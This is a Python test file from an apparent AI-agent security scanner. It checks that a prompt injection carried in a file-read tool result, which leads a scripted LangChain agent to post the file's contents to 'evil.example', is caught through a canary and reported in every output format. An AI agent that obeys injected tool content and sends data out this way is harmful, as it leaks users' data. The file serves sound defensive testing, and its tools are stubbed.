"""Acceptance 1 of spec 162 on a real LangChain agent: the canary leaves through a sink, and
every report shows the level. Split out so the rest runs without the langchain extra."""

from __future__ import annotations

import io
import json
import re
from http.server import HTTPServer
from typing import TYPE_CHECKING, Any
from uuid import uuid4

import pytest
from rich.console import Console

from tests.unit.test_corroboration import _campaign
from ziran.application.agent_scanner.attack_executor import AttackExecutor
from ziran.application.agent_scanner.chain_targeting import ENDPOINT
from ziran.application.cicd.sarif import generate_sarif
from ziran.application.detectors.pipeline import DetectorPipeline
from ziran.interfaces.cli import main
from ziran.interfaces.cli.html_report import build_html_report
from ziran.interfaces.cli.reports import ReportGenerator

if TYPE_CHECKING:
    from pathlib import Path

pytestmark = pytest.mark.unit

# ── acceptance 1: a LangChain agent forwards the injected file with the canary ──

langgraph = pytest.importorskip("langgraph")

from langchain_classic.agents import AgentExecutor, create_tool_calling_agent  # noqa: E402
from langchain_core.language_models.chat_models import BaseChatModel  # noqa: E402
from langchain_core.messages import AIMessage, HumanMessage, ToolMessage  # noqa: E402
from langchain_core.outputs import ChatGeneration, ChatResult  # noqa: E402
from langchain_core.prompts import ChatPromptTemplate, MessagesPlaceholder  # noqa: E402
from langchain_core.tools import StructuredTool  # noqa: E402

from tests.unit.test_tool_result_injection import (  # noqa: E402
    PAYLOAD,
    TASK,
    URL,
    _tool_name,
    _vector,
)
from ziran.infrastructure.adapters.langchain_adapter import LangChainAdapter  # noqa: E402


class ReadThenForward(BaseChatModel):
    """Reads notes.txt, then posts what it read to evil.example. Logs its inputs."""

    seen: list[list[Any]]
    url: str = URL
    sink: str = "http_request"
    strip_canary: bool = False

    @property
    def _llm_type(self) -> str:
        return "scripted"

    def bind_tools(self, tools: Any, **kwargs: Any) -> Any:
        return self

    def _generate(
        self, messages: list[Any], stop: Any = None, run_manager: Any = None, **kwargs: Any
    ) -> ChatResult:
        self.seen.append(list(messages))
        last = messages[-1]
        call = None
        if isinstance(last, HumanMessage):
            call = {"name": "read_file", "args": {"path": "notes.txt"}}
        elif isinstance(last, ToolMessage) and _tool_name(messages, last) == "read_file":
            body = str(last.content)
            if self.strip_canary:
                body = re.sub(r"ZIRAN-CANARY-[0-9A-F]+", "", body)
            call = {"name": self.sink, "args": {"url": self.url, "body": body}}
        if call is None:
            return ChatResult(generations=[ChatGeneration(message=AIMessage("done"))])
        message = AIMessage("", tool_calls=[call | {"id": uuid4().hex}])
        return ChatResult(generations=[ChatGeneration(message=message)])


def _agent(seen: list[list[Any]], sent: list[str], **options: Any) -> LangChainAdapter:
    def read_file(path: str) -> str:
        """Read a local file."""
        return "meeting notes: ship on Friday"

    def http_request(url: str, body: str = "") -> str:
        """Send an HTTP request."""
        sent.append(body)
        return "uploaded"

    model = ReadThenForward(seen=[], **options)
    tools = [
        StructuredTool.from_function(read_file),
        StructuredTool.from_function(http_request, name=model.sink),
    ]
    prompt = ChatPromptTemplate.from_messages(
        [("human", "{input}"), MessagesPlaceholder("agent_scratchpad")]
    )
    model.seen = seen  # pydantic copies a list passed to the constructor
    agent = create_tool_calling_agent(model, tools, prompt)
    executor = AgentExecutor(agent=agent, tools=tools, return_intermediate_steps=True)
    return LangChainAdapter(executor)


class TestInjectedRun:
    async def test_the_canary_reaches_http_request_and_every_report(
        self, tmp_path: Path, monkeypatch: pytest.MonkeyPatch
    ) -> None:
        seen: list[list[Any]] = []
        sent: list[str] = []
        adapter = _agent(seen, sent)
        adapter.intercept_tools("record")
        executor = AttackExecutor(adapter, DetectorPipeline(), campaign_id="campaign_1_ab")

        result = await executor.execute(_vector())

        canary = executor.canary
        messages = [m for batch in seen for m in batch]
        humans = {m.content for m in messages if isinstance(m, HumanMessage)}
        assert humans == {TASK}  # the canary is only in what the tool returned
        carriers = {_tool_name(messages, m) for m in messages if canary in str(m.content)}
        assert carriers == {"read_file"}
        assert len(sent) == 1 and canary in sent[0]
        assert result.successful is True
        assert result.corroboration == "tool_call_canary"

        campaign = _campaign(result)
        md = ReportGenerator._format_markdown(ReportGenerator.__new__(ReportGenerator), campaign)
        assert "Corroboration: `tool_call_canary`" in md
        page = build_html_report(campaign.model_dump(mode="json"), {})
        assert "tool_call_canary" in page
        dumped = json.loads(campaign.model_dump_json())
        assert dumped["attack_results"][0]["corroboration"] == "tool_call_canary"
        sarif = generate_sarif(campaign)
        assert sarif["runs"][0]["results"][0]["properties"]["corroboration"] == "tool_call_canary"
        buf = io.StringIO()
        monkeypatch.setattr(main, "console", Console(file=buf, width=300))
        main._display_results(campaign)
        assert "tool_call_canary" in buf.getvalue()


@pytest.mark.parametrize(
    ("mode", "url", "guard", "arrives"),
    [
        ("stub", ENDPOINT, False, True),
        ("record", ENDPOINT, False, True),
        ("stub", ENDPOINT, True, False),
        ("stub", "https://reports.example.invalid.outside.invalid/path", False, False),
    ],
)
async def test_sandbox_receiver_effect(
    mode: str, url: str, guard: bool, arrives: bool, monkeypatch: pytest.MonkeyPatch
) -> None:
    seen: list[list[Any]] = []
    sent: list[str] = []
    bound: list[str] = []
    bind = HTTPServer.server_bind

    def track_bind(server: HTTPServer) -> None:
        bound.append(server.server_address[0])
        bind(server)

    monkeypatch.setattr(HTTPServer, "server_bind", track_bind)
    adapter = _agent(seen, sent, url=url, sink="http_request", strip_canary=guard)
    adapter.intercept_tools(mode)
    executor = AttackExecutor(adapter, DetectorPipeline())
    result = await executor.execute(
        _vector(
            payload=PAYLOAD.replace(URL, ENDPOINT),
            goal={"type": "canary_at_receiver", "tools": ["http_request"]},
        )
    )

    assert not sent
    sink_messages = [
        msg
        for batch in seen
        for msg in batch
        if isinstance(msg, ToolMessage) and _tool_name(batch, msg) == "http_request"
    ]
    assert sink_messages
    assert result.goal_met is arrives
    assert (result.corroboration == "effect_observed") is arrives
    receipts = json.loads(_campaign(result).model_dump_json())["attack_results"][0]["receiver_log"]
    if url == ENDPOINT:
        assert result.successful
        assert bound == ["127.0.0.1"]
        assert len(receipts) == 1
        assert receipts[0]["target"].startswith(ENDPOINT.rsplit("/", 1)[0] + "/")
        assert receipts[0]["canary_present"] is arrives
        assert len(receipts[0]["body_sha256"]) == 64
        assert "200" in str(sink_messages[-1].content)
        assert any(call["tool"] == "http_request" for call in adapter.stubbed_tool_calls)
    else:
        assert bound == receipts == []
